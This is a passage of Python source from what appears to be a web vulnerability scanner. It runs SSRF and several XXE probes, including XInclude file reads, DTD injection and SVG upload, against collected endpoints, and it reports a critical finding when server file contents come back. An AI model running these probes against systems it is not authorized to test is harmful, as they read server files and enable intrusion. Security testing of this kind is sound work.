            for template in (self._XINCLUDE_TEMPLATE, self._NAMESPACE_CONFUSION_TEMPLATE):
                payload = template.replace("{FILE_PATH}", fpath)
                resp = _post_xml_payload(self.session, url, payload, timeout=10)
                if resp is None:
                    continue
                body = resp.text or ""
                for marker in self._CONFIRM_MARKERS:
                    if marker in body:
                        self.add(bucket, {
                            "type": "XXE — XInclude File Read",
                            "severity": "Critical",
                            "url": url,
                            "payload_file": fpath,
                            "technique": "XInclude (xi:include parse=text)",
                            "evidence": (
                                f"XInclude marker '{marker}' in response: {body[:300]}"
                            ),
                        })
                        logger.warning(
                            f"[XXE-CDATA] XInclude file read confirmed at {url} "
                            f"reading {fpath}"
                        )
                        return


# =============================================================================
# Legacy entry points (backward-compatible with main.py / phases runner)
# =============================================================================

def run_ssrf_xxe_scan(ctx, oast_cfg: Dict = None, run_ssrf: bool = True,
                      run_xxe: bool = True, **kwargs):
    """
    Legacy entry point using ScanContext from main.py.
    Delegates to SSRFScanner and XXEScanner.
    oast_cfg: interactsh dns_domain + OAST settings (passed from phases runner).

    run_ssrf / run_xxe=False: SSRFScanner / XXEScanner'ı ATLA — dedike ``ssrf`` /
    ``xxe`` fazları aynı taramada onları zaten koşturuyorsa runner bunları kapatır
    (eskiden iki tarayıcı da aynı anda iki kez çalışıp ssrf_xxe fazını süre
    tavanına itiyordu). Derin XXE prober'ları her durumda burada koşar.
    """
    session = ctx.session if hasattr(ctx, "session") else kwargs.get("session")
    results = getattr(ctx, "results", {}) or kwargs.get("results", {})

    if oast_cfg is None:
        cfg = getattr(ctx, "config", {}) or {}
        oast_cfg = cfg.get("oast", {}) or {}

    dns_domain = (
        (oast_cfg or {}).get("dns_domain")
        or (oast_cfg or {}).get("interactsh", {}).get("server", "")
    )
    oast_config = OASTConfig(
        enabled=bool((oast_cfg or {}).get("enabled", True)),
        dns_domain=dns_domain or None,
    )
    ssrf_xxe_cfg = SSRFXXEConfig(oast=oast_config)

    # Uç kaydı str ya da {"url": ...} dict olabilir (kaydedilmiş/yeniden yüklenmiş
    # sonuçlar dict tutar) — eskiden set(dict) "unhashable type" ile fazı çökertiyordu.
    def _as_url(item) -> Optional[str]:
        u = item.get("url") if isinstance(item, dict) else item
        return u if isinstance(u, str) and "://" in u else None

    endpoints: Set[str] = set()
    for _src in (results.get("endpoints") or [], getattr(ctx, "endpoints", None) or []):
        for _item in _src:
            _u = _as_url(_item)
            if _u:
                endpoints.add(_u)
    discovery = results.get("discovery", {})
    if isinstance(discovery, dict):
        for u in discovery.get("query", []):
            if isinstance(u, str) and "://" in u:
                endpoints.add(u)

    targets = list(endpoints)
    if not targets:
        base = (
            getattr(ctx, "url", None)
            or getattr(ctx, "base_url", None)
            or getattr(ctx, "target", None)
            or ""
        )
        if base:
            targets = [base]
        else:
            return

    logger.info(
        f"[SSRF/XXE] Scanning {len(targets)} endpoints (oast_domain={dns_domain or 'none'})"
    )

    if run_ssrf:
        ssrf = SSRFScanner(session=session, results=results, config=ssrf_xxe_cfg)
        ssrf.run(targets[0] if targets else "", endpoints=targets)

    if run_xxe:
        xxe = XXEScanner(session=session, results=results, config=ssrf_xxe_cfg)
        xxe.run(targets[0] if targets else "", endpoints=targets)

    # Deep XXE probers — error-based, DTD injection, SVG upload, CDATA/XInclude
    blind_err = BlindXXEErrorProber(session=session, results=results, config=ssrf_xxe_cfg)
    blind_err.run(targets[0] if targets else "", endpoints=targets)

    dtd = DTDInjectionProber(session=session, results=results, config=ssrf_xxe_cfg)
    dtd.run(targets[0] if targets else "", endpoints=targets)

    svg = SVGXXEProber(session=session, results=results, config=ssrf_xxe_cfg)
    svg.run(targets[0] if targets else "", endpoints=targets)

    cdata = XXECDATABypassProber(session=session, results=results, config=ssrf_xxe_cfg)
    cdata.run(targets[0] if targets else "", endpoints=targets)


def run(ctx):
    """Main entry point for generic runner."""
    return run_ssrf_xxe_scan(ctx)


# Alias for main.py dynamic imports
scan = run_ssrf_xxe_scan
